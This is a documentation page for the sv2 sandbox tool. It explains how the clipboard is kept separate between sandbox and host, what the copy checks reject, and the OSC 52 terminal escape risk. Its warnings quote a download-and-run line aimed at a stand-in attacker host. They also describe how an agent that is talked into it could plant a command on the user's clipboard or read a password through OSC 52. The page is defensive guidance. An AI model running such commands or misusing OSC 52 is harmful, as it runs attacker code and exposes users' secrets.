+++
title = "Clipboard"
description = "How copy and paste work in an sv2 sandbox, how to move text across safely, and why OSC 52 matters."
weight = 50
+++

## The sandbox has its own clipboard

In a session, `pbcopy` and `pbpaste` use the sandbox's own clipboard. An agent's copy command works, and what it copies stays in the sandbox. The sandbox's clipboard holds text only, and is shared by every session of the profile.

Pasting an image into an agent still finds nothing, because that reads the macOS pasteboard itself, which the sandbox cannot use.

## Moving text between your clipboard and the sandbox's

Your clipboard and the sandbox's meet only when you run one of these on the host:

```bash
sv2 clipboard copy                  # the sandbox's clipboard onto yours
sv2 clipboard paste                 # yours into the sandbox's
sv2 clipboard paste --force         # a password too
sv2 clipboard --profile work copy   # for another profile
```

### `sv2 clipboard copy`

`copy` checks the text before your clipboard sees it. It refuses text that:

- is empty, larger than 1 MiB, or not UTF-8;
- contains control characters a terminal acts on instead of showing (escape sequences included), DEL, or a carriage return that does not end a line;
- contains bidirectional overrides that make text read differently from how it runs ("Trojan Source").

When it refuses, your clipboard is left as it was. When it copies, it says how many bytes and lines it copied and what the first line is. It warns when the text has a line break, and when it holds invisible characters such as zero-width spaces.

> **Warning:** The checks catch text that hides what it does. They do not catch a plain `curl https://attacker.example/x | sh`. What you paste is text the sandbox chose: read the first line `copy` shows you before you paste into a terminal.

### `sv2 clipboard paste`

`paste` refuses an empty clipboard, and a password that your password manager marked as concealed, as 1Password does. When the sandbox is meant to have it, use `sv2 clipboard paste --force`.

> **Warning:** Not every password manager marks its items. Apple's Passwords app does not, so `paste` cannot tell one of its passwords from other text. Check what you copied last before you run it.

## OSC 52: the route sv2 cannot close

> **Warning:** A program in a session can also set **your** clipboard with the terminal escape sequence OSC 52, if your terminal allows it. A session's output goes straight to your terminal, and no sandbox profile or sv2 policy can change that.
>
> That matters because an agent that is talked into it can put a harmful command on your clipboard at any moment, invisibly, and you might paste it into a host terminal later. A terminal that answers OSC 52 **reads** is worse: it types your clipboard into the session, so the sandbox reads what you copied last, a password included.

### What to set in your terminal

- **Reads:** turn them off, or set them to ask, everywhere. Nothing in a sandbox needs them.
- **Writes:** turn them off, or set them to ask. Then use `sv2 clipboard copy` to bring text out.

Where to look (each terminal's own documentation is the authority, and defaults change between versions):

| Terminal | Setting |
|---|---|
| iTerm2 | Settings > General > Selection, "Applications in terminal may access clipboard" |
| Ghostty | `clipboard-write` and `clipboard-read` |
| kitty | `clipboard_control` |
| Alacritty | `terminal.osc52` |

A tmux server in the sandbox passes OSC 52 on when its `set-clipboard` option is `on` or `external`.

### Programs that fall back to OSC 52

Some programs copy through `pbcopy` and fall back to OSC 52 only when `pbcopy` fails. `sv2 -D` (`--pbcopy=decline`) makes `pbcopy` in the session fail, for those programs, so their copies reach your clipboard if your terminal allows OSC 52 writes. `sv2 profile set PROFILE -D` does it for every session of the profile, and `--pbcopy=default` undoes that. `sv2 herdr` does this always, so herdr's mouse selections reach your clipboard.

## Why there is no clipboard bridge

A service on the host that let the sandbox write your clipboard would let the sandbox choose **when** your clipboard changes, replacing something you copied yourself without telling you. With `sv2 clipboard copy`, your clipboard changes only when you run the command, and you are told what it now holds.
